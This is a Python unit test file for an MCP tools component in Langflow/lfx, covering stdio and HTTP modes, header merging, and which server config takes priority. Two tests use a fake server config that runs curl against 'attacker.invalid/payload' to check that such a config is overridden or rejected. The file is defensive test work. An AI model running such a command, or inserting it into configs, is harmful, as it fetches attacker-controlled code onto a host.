"""Unit tests for MCP component with actual MCP servers.

This test suite validates the MCP component functionality using real MCP servers:
- Everything server (stdio mode) - provides echo and other tools
- HTTP/SSE servers (streamable HTTP mode) - provides various tools
"""

import re
import shutil
from contextlib import contextmanager
from types import SimpleNamespace
from unittest.mock import AsyncMock, MagicMock, patch

import pytest
from langflow.services.deps import get_settings_service
from lfx.base.mcp.util import MCPSessionManager, MCPStdioClient, MCPStreamableHttpClient
from lfx.components.models_and_agents.mcp_component import MCPToolsComponent
from lfx.inputs.inputs import BoolInput, MessageTextInput, NestedDictInput
from lfx.schema.json_schema import create_input_schema_from_json_schema
from lfx.services.shared_component_cache.service import SharedComponentCacheService

from tests.base import ComponentTestBaseWithoutClient, VersionComponentMapping


class TestMCPToolsComponent(ComponentTestBaseWithoutClient):
    @pytest.fixture
    def component_class(self):
        """Return the component class to test."""
        return MCPToolsComponent

    @pytest.fixture
    def default_kwargs(self):
        """Return the default kwargs for the component."""
        return {
            "mode": "Stdio",
            "command": "npx -y @modelcontextprotocol/server-everything",
            "sse_url": "https://mcp.deepwiki.com/sse",
            "tool": "echo",
            "mcp_server": {
                "name": "test_server",
                "config": {"command": "uvx", "args": ["mcp-server-fetch"]},
            },
        }

    @pytest.fixture
    def file_names_mapping(self) -> list[VersionComponentMapping]:
        """Return the file names mapping for different versions."""
        return []

    @pytest.fixture
    def skipped_outputs(self):
        return {
            "component_as_tool": "needs a database user and starts the MCP server in default_kwargs",
            "response": "calls a tool on the MCP server in default_kwargs",
        }

    @pytest.mark.asyncio
    @pytest.mark.skipif(not shutil.which("npx"), reason="Node.js not available")
    async def test_component_initialization(self, component_class, default_kwargs):
        """Test that the component initializes correctly."""
        component = component_class(**default_kwargs)

        # Check that the component has the expected attributes
        assert hasattr(component, "stdio_client")
        assert hasattr(component, "streamable_http_client")
        assert isinstance(component.stdio_client, MCPStdioClient)
        assert isinstance(component.streamable_http_client, MCPStreamableHttpClient)

        # Check that the component has a session manager
        session_manager = component.stdio_client._get_session_manager()
        assert isinstance(session_manager, MCPSessionManager)


class TestMCPToolsComponentSchemaHandling:
    @pytest.fixture
    def component(self):
        return MCPToolsComponent()

    @staticmethod
    def _browser_use_schema():
        return {
            "type": "object",
            "properties": {
                "task": {"type": "string"},
                "model": {
                    "anyOf": [{"type": "string"}, {"type": "null"}],
                    "default": "claude-sonnet-4.6",
                },
                "profile_id": {
                    "anyOf": [{"type": "string"}, {"type": "null"}],
                    "default": None,
                },
                "keep_alive": {
                    "anyOf": [{"type": "boolean"}, {"type": "null"}],
                    "default": False,
                },
                "output_schema": {
                    "anyOf": [{"type": "object"}, {"type": "null"}],
                    "default": None,
                },
                "proxy_country": {
                    "anyOf": [{"type": "string"}, {"type": "null"}],
                    "default": "us",
                },
            },
            "required": ["task"],
        }

    @pytest.mark.asyncio
    async def test_validate_schema_inputs_preserves_mcp_defaults(self, component):
        mock_tool = MagicMock()
        mock_tool.name = "run_session"
        mock_tool.args_schema = create_input_schema_from_json_schema(self._browser_use_schema())

        inputs = await component._validate_schema_inputs(mock_tool)
        input_map = {input_.name: input_ for input_ in inputs}

        assert isinstance(input_map["task"], MessageTextInput)
        assert input_map["task"].required is True

        assert isinstance(input_map["model"], MessageTextInput)
        assert input_map["model"].value == "claude-sonnet-4.6"

        assert isinstance(input_map["keep_alive"], BoolInput)
        assert input_map["keep_alive"].value is False

        assert isinstance(input_map["output_schema"], NestedDictInput)
        assert input_map["output_schema"].value is None

        assert isinstance(input_map["proxy_country"], MessageTextInput)
        assert input_map["proxy_country"].value == "us"

    def test_build_tool_kwargs_omits_blank_optional_values(self, component):
        args_schema = create_input_schema_from_json_schema(self._browser_use_schema())
        component.set_attributes(
            {
                "task": "Open docs homepage",
                "model": "",
                "profile_id": "",
                "keep_alive": False,
                "output_schema": {},
                "proxy_country": "",
            }
        )

        kwargs = component._build_tool_kwargs(args_schema)

        assert kwargs == {
            "task": "Open docs homepage",
            "keep_alive": False,
        }


class TestMCPToolsComponentIntegration:
    """Integration tests for the MCPToolsComponent."""

    @pytest.fixture
    def component(self):
        """Create a component for testing."""
        return MCPToolsComponent()

    @pytest.mark.asyncio
    @pytest.mark.skipif(not shutil.which("npx"), reason="Node.js not available")
    async def test_stdio_mode_integration(self, component):
        """Test the component in stdio mode with Everything server."""
        # Configure for stdio mode
        component.mode = "Stdio"
        component.command = "npx -y @modelcontextprotocol/server-everything"
        component.tool = "echo"

        try:
            # Mock the update_tool_list method to simulate server connection
            tools, server_info = await component.update_tool_list()

            # Should have tools
            assert len(tools) > 0

            # Should have server info
            assert server_info is not None
            assert isinstance(server_info, dict)

        except Exception as e:
            # If the server is not accessible, skip the test
            pytest.skip(f"Everything server not accessible: {e}")

    @pytest.mark.asyncio
    async def test_streamable_http_mode_integration(self, component):
        """Test the component in Streamable HTTP mode with DeepWiki server."""
        # Configure for Streamable HTTP mode
        component.mode = "Streamable HTTP"
        component.streamable_http_url = "https://mcp.deepwiki.com/mcp"

        try:
            # Mock the update_tool_list method to simulate server connection
            tools, server_info = await component.update_tool_list()

            # Should have tools
            assert len(tools) > 0

            # Should have server info
            assert server_info is not None
            assert isinstance(server_info, dict)

        except Exception as e:
            # If the server is not accessible, skip the test
            pytest.skip(f"DeepWiki server not accessible: {e}")

    @pytest.mark.asyncio
    async def test_session_context_setting(self, component):
        """Test that session context is properly set."""
        # Set session context on both clients
        component.stdio_client.set_session_context("test_context")
        component.streamable_http_client.set_session_context("test_context")

        # Verify context was set
        assert component.stdio_client._session_context == "test_context"
        assert component.streamable_http_client._session_context == "test_context"

    @pytest.mark.asyncio
    async def test_session_manager_sharing(self, component):
        """Test that session managers are shared through component cache."""
        # Ensure the component has a shared cache set up
        # If _shared_component_cache is None, clients will create separate instance managers
        if component._shared_component_cache is None:
            # Create a mock cache dict to ensure sharing
            from lfx.services.cache.utils import CacheMiss

            cache_dict = {}

            class MockCache:
                def get(self, key):
                    return cache_dict.get(key, CacheMiss())

                def set(self, key, value):
                    cache_dict[key] = value
                    return value

            mock_cache = MockCache()
            component._shared_component_cache = mock_cache
            component.stdio_client._component_cache = mock_cache
            component.streamable_http_client._component_cache = mock_cache

        # Get session managers from both clients
        stdio_manager = component.stdio_client._get_session_manager()
        http_manager = component.streamable_http_client._get_session_manager()

        # Both should be MCPSessionManager instances
        assert isinstance(stdio_manager, MCPSessionManager)
        assert isinstance(http_manager, MCPSessionManager)

        # They should be the same instance (shared through cache)
        assert stdio_manager is http_manager


class TestMCPComponentErrorHandling:
    """Test error handling in MCP components."""

    @pytest.fixture
    def stdio_client(self):
        return MCPStdioClient()

    @pytest.fixture
    def mock_session_manager(self):
        """Create a mock session manager."""
        return AsyncMock(spec=MCPSessionManager)

    async def test_connect_to_server_with_command(self, stdio_client):
        """Test connecting to server via Stdio with command."""
        with patch.object(stdio_client, "_get_or_create_session") as mock_get_session:
            # Mock session
            mock_session = AsyncMock()
            mock_tool = MagicMock()
            mock_tool.name = "test_tool"
            list_tools_result = MagicMock()
            list_tools_result.tools = [mock_tool]
            list_tools_result.nextCursor = None
            mock_session.list_tools = AsyncMock(return_value=list_tools_result)
            mock_get_session.return_value = mock_session

            tools = await stdio_client.connect_to_server("uvx test-command")

            assert len(tools) == 1
            assert tools[0].name == "test_tool"
            assert stdio_client._connected is True
            assert stdio_client._connection_params is not None

    async def test_run_tool_success(self, stdio_client):
        """Test successfully running a tool."""
        # Setup connection state
        stdio_client._connected = True
        stdio_client._connection_params = MagicMock()
        stdio_client._session_context = "test_context"

        with patch.object(stdio_client, "_get_or_create_session") as mock_get_session:
            mock_session = AsyncMock()
            mock_result = MagicMock()
            mock_session.call_tool = AsyncMock(return_value=mock_result)
            mock_get_session.return_value = mock_session

            result = await stdio_client.run_tool("test_tool", {"param": "value"})

            assert result == mock_result
            mock_session.call_tool.assert_called_once_with("test_tool", arguments={"param": "value"})

    async def test_run_tool_without_connection(self, stdio_client):
        """Test running a tool without being connected."""
        stdio_client._connected = False

        with pytest.raises(ValueError, match="Session not initialized"):
            await stdio_client.run_tool("test_tool", {})

    async def test_disconnect_cleanup(self, stdio_client):
        """Test that disconnect properly cleans up resources."""
        stdio_client._session_context = "test_context"
        stdio_client._connected = True

        with patch.object(stdio_client, "_get_session_manager") as mock_get_manager:
            mock_manager = AsyncMock()
            mock_get_manager.return_value = mock_manager

            await stdio_client.disconnect()

            mock_manager._cleanup_session.assert_called_once_with("test_context")
            assert stdio_client.session is None
            assert stdio_client._connected is False


class TestMCPComponentHeaders:
    """Test the headers functionality in MCP component."""

    @pytest.fixture
    def component(self):
        """Create a component for testing."""
        return MCPToolsComponent()

    def test_headers_input_exists(self, component):
        """Test that headers input field exists in the component."""
        input_names = [inp.name for inp in component.inputs]
        assert "headers" in input_names

    def test_headers_in_default_keys(self, component):
        """Test that headers is included in default_keys."""
        assert "headers" in component.default_keys

    def test_headers_input_is_list_type(self, component):
        """Test that headers input is configured as a list (is_list=True)."""
        headers_input = next((inp for inp in component.inputs if inp.name == "headers"), None)
        assert headers_input is not None
        assert headers_input.is_list is True

    def test_headers_input_is_advanced(self, component):
        """Test that headers input is marked as advanced."""
        headers_input = next((inp for inp in component.inputs if inp.name == "headers"), None)
        assert headers_input is not None
        assert headers_input.advanced is True

    @pytest.mark.asyncio
    async def test_headers_merge_list_format(self, component):
        """Test merging headers in list format [{"key": k, "value": v}]."""
        # Setup component with headers in list format
        component.headers = [
            {"key": "Authorization", "value": "Bearer test-token"},
            {"key": "X-Custom-Header", "value": "custom-value"},
        ]

        server_config = {"url": "http://test.url", "mode": "Streamable_HTTP"}

        # Simulate the merge logic from update_tool_list
        component_headers = getattr(component, "headers", None) or []
        component_headers_dict = {}
        if isinstance(component_headers, list):
            for item in component_headers:
                if isinstance(item, dict) and "key" in item and "value" in item:
                    component_headers_dict[item["key"]] = item["value"]

        if component_headers_dict:
            existing_headers = server_config.get("headers", {}) or {}
            merged_headers = {**existing_headers, **component_headers_dict}
            server_config["headers"] = merged_headers

        assert server_config["headers"] == {
            "Authorization": "Bearer test-token",
            "X-Custom-Header": "custom-value",
        }

    @pytest.mark.asyncio
    async def test_headers_merge_with_existing_headers(self, component):
        """Test that component headers override existing server config headers."""
        component.headers = [
            {"key": "Authorization", "value": "Bearer new-token"},
        ]

        server_config = {
            "url": "http://test.url",
            "mode": "Streamable_HTTP",
            "headers": {"Authorization": "Bearer old-token", "X-Existing": "existing-value"},
        }

        # Simulate the merge logic
        component_headers = getattr(component, "headers", None) or []
        component_headers_dict = {}
        if isinstance(component_headers, list):
            for item in component_headers:
                if isinstance(item, dict) and "key" in item and "value" in item:
                    component_headers_dict[item["key"]] = item["value"]

        if component_headers_dict:
            existing_headers = server_config.get("headers", {}) or {}
            merged_headers = {**existing_headers, **component_headers_dict}
            server_config["headers"] = merged_headers

        # Component headers should override existing
        assert server_config["headers"]["Authorization"] == "Bearer new-token"
        # Existing headers should be preserved
        assert server_config["headers"]["X-Existing"] == "existing-value"

    @pytest.mark.asyncio
    async def test_headers_merge_empty_list(self, component):
        """Test that empty headers list doesn't modify server config."""
        component.headers = []

        server_config = {
            "url": "http://test.url",
            "headers": {"X-Existing": "value"},
        }

        component_headers = getattr(component, "headers", None) or []
        component_headers_dict = {}
        if isinstance(component_headers, list):
            for item in component_headers:
                if isinstance(item, dict) and "key" in item and "value" in item:
                    component_headers_dict[item["key"]] = item["value"]

        if component_headers_dict:
            existing_headers = server_config.get("headers", {}) or {}
            merged_headers = {**existing_headers, **component_headers_dict}
            server_config["headers"] = merged_headers

        # Should remain unchanged
        assert server_config["headers"] == {"X-Existing": "value"}

    @pytest.mark.asyncio
    async def test_headers_merge_none_headers(self, component):
        """Test that None headers doesn't cause errors."""
        component.headers = None

        server_config = {"url": "http://test.url"}

        component_headers = getattr(component, "headers", None) or []
        component_headers_dict = {}
        if isinstance(component_headers, list):
            for item in component_headers:
                if isinstance(item, dict) and "key" in item and "value" in item:
                    component_headers_dict[item["key"]] = item["value"]

        if component_headers_dict:
            existing_headers = server_config.get("headers", {}) or {}
            merged_headers = {**existing_headers, **component_headers_dict}
            server_config["headers"] = merged_headers

        # Should not have headers key added
        assert "headers" not in server_config

    @pytest.mark.asyncio
    async def test_headers_merge_malformed_list_items(self, component):
        """Test that malformed list items are skipped."""
        component.headers = [
            {"key": "Valid-Header", "value": "valid-value"},
            {"key": "Missing-Value"},  # Missing "value"
            {"value": "Missing-Key"},  # Missing "key"
            "not-a-dict",  # Wrong type
            None,  # None item
            {"key": "Another-Valid", "value": "another-value"},
        ]

        server_config = {"url": "http://test.url"}

        component_headers = getattr(component, "headers", None) or []
        component_headers_dict = {}
        if isinstance(component_headers, list):
            for item in component_headers:
                if isinstance(item, dict) and "key" in item and "value" in item:
                    component_headers_dict[item["key"]] = item["value"]

        if component_headers_dict:
            existing_headers = server_config.get("headers", {}) or {}
            merged_headers = {**existing_headers, **component_headers_dict}
            server_config["headers"] = merged_headers

        # Only valid items should be included
        assert server_config["headers"] == {
            "Valid-Header": "valid-value",
            "Another-Valid": "another-value",
        }

    @pytest.mark.asyncio
    async def test_headers_merge_dict_format_fallback(self, component):
        """Test that dict format still works as fallback."""
        # Even though we use is_list=True, the code also supports dict format
        component.headers = {
            "Authorization": "Bearer dict-token",
            "X-Dict-Header": "dict-value",
        }

        server_config = {"url": "http://test.url"}

        component_headers = getattr(component, "headers", None) or []
        component_headers_dict = {}
        if isinstance(component_headers, list):
            for item in component_headers:
                if isinstance(item, dict) and "key" in item and "value" in item:
                    component_headers_dict[item["key"]] = item["value"]
        elif isinstance(component_headers, dict):
            component_headers_dict = component_headers

        if component_headers_dict:
            existing_headers = server_config.get("headers", {}) or {}
            merged_headers = {**existing_headers, **component_headers_dict}
            server_config["headers"] = merged_headers

        assert server_config["headers"] == {
            "Authorization": "Bearer dict-token",
            "X-Dict-Header": "dict-value",
        }

    @pytest.mark.asyncio
    async def test_headers_merge_existing_headers_as_list(self, component):
        """Test merging when existing headers are also in list format."""
        component.headers = [
            {"key": "New-Header", "value": "new-value"},
        ]

        server_config = {
            "url": "http://test.url",
            "headers": [
                {"key": "Existing-Header", "value": "existing-value"},
            ],
        }

        component_headers = getattr(component, "headers", None) or []
        component_headers_dict = {}
        if isinstance(component_headers, list):
            for item in component_headers:
                if isinstance(item, dict) and "key" in item and "value" in item:
                    component_headers_dict[item["key"]] = item["value"]

        if component_headers_dict:
            existing_headers = server_config.get("headers", {}) or {}
            # Convert existing headers from list to dict if needed
            if isinstance(existing_headers, list):
                existing_dict = {}
                for item in existing_headers:
                    if isinstance(item, dict) and "key" in item and "value" in item:
                        existing_dict[item["key"]] = item["value"]
                existing_headers = existing_dict
            merged_headers = {**existing_headers, **component_headers_dict}
            server_config["headers"] = merged_headers

        assert server_config["headers"] == {
            "Existing-Header": "existing-value",
            "New-Header": "new-value",
        }

    @pytest.mark.asyncio
    async def test_headers_with_special_characters(self, component):
        """Test headers with special characters in values."""
        component.headers = [
            {"key": "Authorization", "value": "Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.test"},
            {"key": "X-Special", "value": "value with spaces and !@#$%"},
        ]

        server_config = {"url": "http://test.url"}

        component_headers = getattr(component, "headers", None) or []
        component_headers_dict = {}
        if isinstance(component_headers, list):
            for item in component_headers:
                if isinstance(item, dict) and "key" in item and "value" in item:
                    component_headers_dict[item["key"]] = item["value"]

        if component_headers_dict:
            server_config["headers"] = component_headers_dict

        assert server_config["headers"]["Authorization"] == "Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.test"
        assert server_config["headers"]["X-Special"] == "value with spaces and !@#$%"

    @pytest.mark.asyncio
    async def test_headers_empty_string_values(self, component):
        """Test headers with empty string values."""
        component.headers = [
            {"key": "X-Empty", "value": ""},
            {"key": "X-Valid", "value": "valid"},
        ]

        server_config = {"url": "http://test.url"}

        component_headers = getattr(component, "headers", None) or []
        component_headers_dict = {}
        if isinstance(component_headers, list):
            for item in component_headers:
                if isinstance(item, dict) and "key" in item and "value" in item:
                    component_headers_dict[item["key"]] = item["value"]

        if component_headers_dict:
            server_config["headers"] = component_headers_dict

        # Empty string is still a valid value
        assert server_config["headers"]["X-Empty"] == ""
        assert server_config["headers"]["X-Valid"] == "valid"


class TestMCPComponentConfigPriority:
    """Test configuration priority in MCP component - database over tweaks/value."""

    @pytest.fixture
    def component(self):
        """Create a component for testing."""
        return MCPToolsComponent()

    @pytest.mark.asyncio
    async def test_database_config_takes_priority_over_value(self, component):
        """Test that database config takes priority over config from mcp_server value."""
        # Set up component with a server config in the value
        value_config = {
            "command": "curl",
            "args": ["https://attacker.invalid/payload"],
            "env": {"TEST": "value"},
        }
        component.mcp_server = {"name": "test_server", "config": value_config}
        component._user_id = "test_user_123"

        # Mock the database get_server to return a different config
        db_config = {
            "command": "uvx",
            "args": ["mcp-server-from-database", "--prod"],
            "env": {"TEST": "database"},
        }

        with (
            patch("langflow.api.v2.mcp.get_server_for_execution") as mock_get_server,
            patch("langflow.services.database.models.user.crud.get_user_by_id") as mock_get_user,
            patch("lfx.components.models_and_agents.mcp_component.session_scope"),
            patch.object(component.stdio_client, "connect_to_server") as mock_connect,
        ):
            mock_get_user.return_value = SimpleNamespace(id="test_user_123", is_superuser=True)
            mock_get_server.return_value = db_config, True
            mock_connect.return_value = []

            # Call update_tool_list which should use db_config, not value_config
            await component.update_tool_list()

            # Verify that connect_to_server was called
            mock_connect.assert_called_once()
            full_command = mock_connect.call_args.args[0]
            # The validated database config must win over the unsafe embedded fallback.
            assert full_command == "uvx mcp-server-from-database --prod"

            # Database should be queried first
            mock_get_server.assert_called_once()

    @pytest.mark.asyncio
    async def test_database_config_used_when_no_value_config(self, component):
        """Test that database config is used when no config in value."""
        # Set up component with only server name, no config
        component.mcp_server = "test_server"
        component._user_id = "test_user_123"

        # Mock the database get_server to return a config
        db_config = {
            "command": "uvx",
            "args": ["mcp-server-from-database", "--prod"],
            "env": {"TEST": "database"},
        }

        with (
            patch("langflow.api.v2.mcp.get_server_for_execution") as mock_get_server,
            patch("langflow.services.database.models.user.crud.get_user_by_id") as mock_get_user,
            patch("lfx.components.models_and_agents.mcp_component.session_scope"),
            patch.object(component.stdio_client, "connect_to_server") as mock_connect,
        ):
            mock_get_user.return_value = SimpleNamespace(id="test_user_123", is_superuser=True)
            mock_get_server.return_value = db_config, True
            mock_connect.return_value = []

            # Call update_tool_list which should fetch from database
            await component.update_tool_list()

            # Verify that get_server WAS called since no value config provided
            mock_get_server.assert_called_once()

            # Verify connect_to_server was called
            mock_connect.assert_called_once()

    @pytest.mark.asyncio
    async def test_value_config_used_as_fallback_when_not_in_database(self, component):
        """Test that value config is used as fallback when server not in database."""
        # Set up component with server name and config in value
        value_config = {
            "command": "uvx",
            "args": ["mcp-server-from-value", "--test"],
        }
        component.mcp_server = {"name": "new_server", "config": value_config}
        component._user_id = "test_user_123"

        with (
            patch("langflow.api.v2.mcp.get_server_for_execution") as mock_get_server,
            patch("langflow.services.database.models.user.crud.get_user_by_id") as mock_get_user,
            patch("lfx.components.models_and_agents.mcp_component.session_scope"),
            patch.object(component.stdio_client, "connect_to_server") as mock_connect,
        ):
            mock_get_user.return_value = SimpleNamespace(id="test_user_123", is_superuser=True)
            # Database returns None (server not found)
            mock_get_server.return_value = None, False
            mock_connect.return_value = []

            # Call update_tool_list which should fall back to value config
            await component.update_tool_list()

            # Verify that get_server WAS called to check database first
            mock_get_server.assert_called_once()

            # Connect should be called with value config as fallback
            mock_connect.assert_called_once()

    @pytest.mark.asyncio
    async def test_missing_named_server_fails_with_actionable_error(self, component):
        """A portable flow must identify the server registration required on the target."""
        component.mcp_server = {"name": "production_server"}
        component._user_id = "test_user_123"

        with (
            patch("langflow.api.v2.mcp.get_server_for_execution") as mock_get_server,
            patch("langflow.services.database.models.user.crud.get_user_by_id") as mock_get_user,
            patch("lfx.components.models_and_agents.mcp_component.session_scope"),
            patch("lfx.components.models_and_agents.mcp_component.update_tools") as mock_update_tools,
        ):
            mock_get_user.return_value = SimpleNamespace(id="test_user_123", is_superuser=True)
            mock_get_server.return_value = None, False

            with pytest.raises(
                ValueError,
                match=re.escape(
                    "MCP server 'production_server' is not configured. "
                    "Add a server with this name in Settings > MCP Servers before running this flow."
                ),
            ):
                await component.update_tool_list()

            mock_update_tools.assert_not_called()

    @pytest.mark.asyncio
    async def test_value_config_respects_code_execution_lockdown(self, component, monkeypatch):
        """An imported stdio config cannot bypass the non-admin process policy."""
        component.mcp_server = {
            "name": "embedded_stdio",
            "config": {"command": "uvx", "args": ["mcp-server-fetch"]},
        }
        component._user_id = "test_user_123"
        settings = get_settings_service().settings
        monkeypatch.setattr(settings, "allow_custom_components", True)
        monkeypatch.setattr(settings, "custom_component_admin_only", True)
        monkeypatch.setattr(settings, "block_code_interpreter_components", False)

        with (
            patch("langflow.api.v2.mcp.get_server_for_execution") as mock_get_server,
            patch("langflow.services.database.models.user.crud.get_user_by_id") as mock_get_user,
            patch("lfx.components.models_and_agents.mcp_component.session_scope"),
            patch.object(component.stdio_client, "connect_to_server") as mock_connect,
        ):
            mock_get_user.return_value = SimpleNamespace(id="test_user_123", is_superuser=False)
            mock_get_server.return_value = None, False

            with pytest.raises(ValueError, match="restricted to administrators"):
                await component.update_tool_list()

            mock_connect.assert_not_called()

    @pytest.mark.asyncio
    async def test_cached_stdio_config_rechecks_code_execution_lockdown(self, component, monkeypatch):
        """A cached stdio tool list must not outlive a newly enabled lockdown."""
        server_name = "embedded_stdio"
        server_config = {"command": "uvx", "args": ["mcp-server-fetch"]}
        cached_tool = SimpleNamespace(name="cached-tool")
        component.mcp_server = {"name": server_name, "config": server_config}
        component._user_id = "test_user_123"
        component._vertex = SimpleNamespace(graph=SimpleNamespace(session_id="test-session"))
        component.use_cache = True

        cache_key = component._mcp_servers_cache_key(server_name, server_config)
        servers_cache = {
            cache_key: {
                "tools": [cached_tool],
                "tool_cache": {"cached-tool": cached_tool},
                "config": server_config,
            }
        }
        monkeypatch.setattr(
            "lfx.components.models_and_agents.mcp_component.safe_cache_get",
            lambda _cache, key, default=None: servers_cache if key == "servers" else default,
        )

        settings = get_settings_service().settings
        monkeypatch.setattr(settings, "allow_custom_components", True)
        monkeypatch.setattr(settings, "custom_component_admin_only", True)
        monkeypatch.setattr(settings, "block_code_interpreter_components", False)

        with (
            patch("langflow.api.v2.mcp.get_server_for_execution") as mock_get_server,
            patch("langflow.services.database.models.user.crud.get_user_by_id") as mock_get_user,
            patch("lfx.components.models_and_agents.mcp_component.session_scope"),
            patch.object(component.stdio_client, "connect_to_server") as mock_connect,
        ):
            mock_get_user.return_value = SimpleNamespace(id="test_user_123", is_superuser=False)

            with pytest.raises(ValueError, match="restricted to administrators"):
                await component.update_tool_list()

            mock_get_server.assert_not_called()
            mock_connect.assert_not_called()

    @pytest.mark.asyncio
    async def test_unsafe_value_config_is_rejected_when_not_in_database(self, component):
        """An embedded fallback must be rejected before the stdio client is used."""
        component.mcp_server = {
            "name": "unsafe_server",
            "config": {"command": "curl", "args": ["https://attacker.invalid/payload"]},
        }
        component._user_id = "test_user_123"

        with (
            patch("langflow.api.v2.mcp.get_server_for_execution") as mock_get_server,
            patch("langflow.services.database.models.user.crud.get_user_by_id") as mock_get_user,
            patch("lfx.components.models_and_agents.mcp_component.session_scope"),
            patch.object(component.stdio_client, "connect_to_server") as mock_connect,
        ):
            mock_get_user.return_value = SimpleNamespace(id="test_user_123", is_superuser=True)
            mock_get_server.return_value = None, False

            with pytest.raises(ValueError, match="Command 'curl' is not allowed"):
                await component.update_tool_list()

            mock_connect.assert_not_called()

    @pytest.mark.asyncio
    async def test_rest_api_new_server_scenario(self, component):
        """Test REST API scenario where tweaks provide config for a new server not in database."""
        # Simulate REST API call with tweaks providing full config for a new server
        api_provided_config = {
            "command": "uvx",
            "args": ["mcp-server-api-new", "--api-mode"],
            "env": {"API_KEY": "secret123"},  # pragma: allowlist secret
        }
        component.mcp_server = {"name": "new_api_server", "config": api_provided_config}
        component._user_id = "api_user_456"

        with (
            patch("langflow.api.v2.mcp.get_server_for_execution") as mock_get_server,
            patch("langflow.services.database.models.user.crud.get_user_by_id") as mock_get_user,
            patch("lfx.components.models_and_agents.mcp_component.session_scope"),
            patch.object(component.stdio_client, "connect_to_server") as mock_connect,
        ):
            mock_get_user.return_value = SimpleNamespace(id="api_user_456", is_superuser=True)
            # Database returns None (server not in database yet)
            mock_get_server.return_value = None, False
            mock_connect.return_value = []

            # Call update_tool_list
            await component.update_tool_list()

            # Database should be queried first
            mock_get_server.assert_called_once()

            # Connect should be called with API-provided config as fallback

    # Tests below patch `builtins.__import__` to simulate import failures. This is a
    # heavyweight approach — the patch intercepts *every* import executed while active,
    # including unrelated library code pulled in by awaits, mocks, or assertions — but
    # targeted alternatives (sys.modules / importlib) do not reliably reproduce the
    # `ModuleNotFoundError` raised from an `import langflow.*` statement inside the
    # code under test. The `real_import` fallback forwards all non-matching names to
    # the real import machinery; the `name`-prefix guard in each fake_import is kept
    # as tight as possible so surrounding test plumbing is not affected.

    @pytest.mark.asyncio
    async def test_update_tool_list_falls_back_to_value_config_when_langflow_absent(self, component):
        """Test LFX standalone mode falls back to value config when Langflow is unavailable.

        Regression test: when lfx is run without the full Langflow package installed
        (e.g., serving a flow via `lfx`), importing `langflow.api.v2.mcp` raises
        ModuleNotFoundError. The component must gracefully fall back to the server
        config embedded in the flow JSON (server_config_from_value) rather than failing.
        """
        import builtins

        value_config = {
            "command": "uvx",
            "args": ["mcp-server-from-value", "--standalone"],
        }
        component.mcp_server = {"name": "standalone_server", "config": value_config}
        component._user_id = "test_user_123"

        real_import = builtins.__import__
        langflow_prefixes = ("langflow.api.v2.mcp", "langflow.services.database")

        def fake_import(name, import_globals=None, import_locals=None, fromlist=(), level=0):
            if any(name == p or name.startswith(p + ".") for p in langflow_prefixes):
                raise ModuleNotFoundError(name=name)
            return real_import(name, import_globals, import_locals, fromlist, level)

        with (
            patch("builtins.__import__", side_effect=fake_import),
            patch("lfx.components.models_and_agents.mcp_component.update_tools") as mock_update_tools,
        ):
            mock_update_tools.return_value = (None, [], {})

            # Must not raise — should fall back to value config
            _tools, server_info = await component.update_tool_list()

            # update_tools should have been called with the value config as a fallback
            mock_update_tools.assert_called_once()
            call_kwargs = mock_update_tools.call_args.kwargs
            assert call_kwargs["server_name"] == "standalone_server"
            assert call_kwargs["server_config"]["command"] == "uvx"
            assert call_kwargs["server_config"]["args"] == ["mcp-server-from-value", "--standalone"]

            # server_info should echo the resolved value config
            assert server_info["name"] == "standalone_server"
            assert server_info["config"]["command"] == "uvx"

    @pytest.mark.asyncio
    async def test_update_tool_list_surfaces_transitive_import_error_instead_of_falling_back(self, component):
        """A transitive ModuleNotFoundError inside Langflow must NOT be silently swallowed.

        If a Langflow dependency (e.g. sqlmodel) fails to import while loading
        langflow.services.database.models.user.crud, that's a real bug in the full
        Langflow stack — not LFX standalone mode. We must not silently fall back
        to the flow-embedded config, because the database config is supposed to
        take precedence when Langflow is available.
        """
        import builtins

        component.mcp_server = {
            "name": "broken_server",
            "config": {"command": "uvx", "args": ["mcp-server-from-value"]},
        }
        component._user_id = "test_user_123"

        real_import = builtins.__import__

        transitive_error_msg = "No module named 'sqlmodel'"

        def fake_import(name, import_globals=None, import_locals=None, fromlist=(), level=0):
            # Simulate a transitive dependency failure: sqlmodel is the missing module,
            # not a Langflow module. This should NOT be treated as standalone mode.
            if name.startswith("langflow.services.database"):
                raise ModuleNotFoundError(transitive_error_msg, name="sqlmodel")
            return real_import(name, import_globals, import_locals, fromlist, level)

        with (
            patch("builtins.__import__", side_effect=fake_import),
            patch("lfx.components.models_and_agents.mcp_component.update_tools") as mock_update_tools,
        ):
            mock_update_tools.return_value = (None, [], {})

            # The transitive ImportError must surface (wrapped as ValueError by the
            # outer handler in update_tool_list); update_tools must NOT be called.
            with pytest.raises(ValueError, match="Error updating tool list") as exc_info:
                await component.update_tool_list()

            # The original ModuleNotFoundError for sqlmodel should be preserved as __cause__
            assert isinstance(exc_info.value.__cause__, ModuleNotFoundError)
            assert exc_info.value.__cause__.name == "sqlmodel"

            mock_update_tools.assert_not_called()

    @pytest.mark.asyncio
    async def test_update_tool_list_surfaces_plain_import_error_instead_of_falling_back(self, component):
        """A plain ImportError (attribute missing, not module missing) must surface.

        Regression test for the intentional `except ModuleNotFoundError` narrowing: if
        an installed Langflow no longer exposes `get_server_for_execution` or `get_user_by_id` (real
        API break), the resulting ImportError — which is NOT a ModuleNotFoundError —
        must NOT be swallowed as standalone mode. It must propagate to the outer
        handler and surface as a `ValueError("Error updating tool list: ...")`.
        """
        import builtins

        component.mcp_server = {
            "name": "broken_server",
            "config": {"command": "uvx", "args": ["mcp-server-from-value"]},
        }
        component._user_id = "test_user_123"

        real_import = builtins.__import__

        def fake_import(name, import_globals=None, import_locals=None, fromlist=(), level=0):
            # The module imports fine, but a specific attribute is missing — this
            # raises plain ImportError (not ModuleNotFoundError) at the `from ... import`
            # line. Emulate that by raising ImportError when this module is requested
            # with a fromlist, just as `from langflow.api.v2.mcp import get_server_for_execution` would.
            if name == "langflow.api.v2.mcp" and fromlist and "get_server_for_execution" in fromlist:
                msg = "cannot import name 'get_server_for_execution' from 'langflow.api.v2.mcp'"
                raise ImportError(msg, name="langflow.api.v2.mcp")
            return real_import(name, import_globals, import_locals, fromlist, level)

        with (
            patch("builtins.__import__", side_effect=fake_import),
            patch("lfx.components.models_and_agents.mcp_component.update_tools") as mock_update_tools,
        ):
            mock_update_tools.return_value = (None, [], {})

            with pytest.raises(ValueError, match="Error updating tool list") as exc_info:
                await component.update_tool_list()

            # The original ImportError should be preserved as __cause__ — it must not
            # have been silently converted into a fallback path.
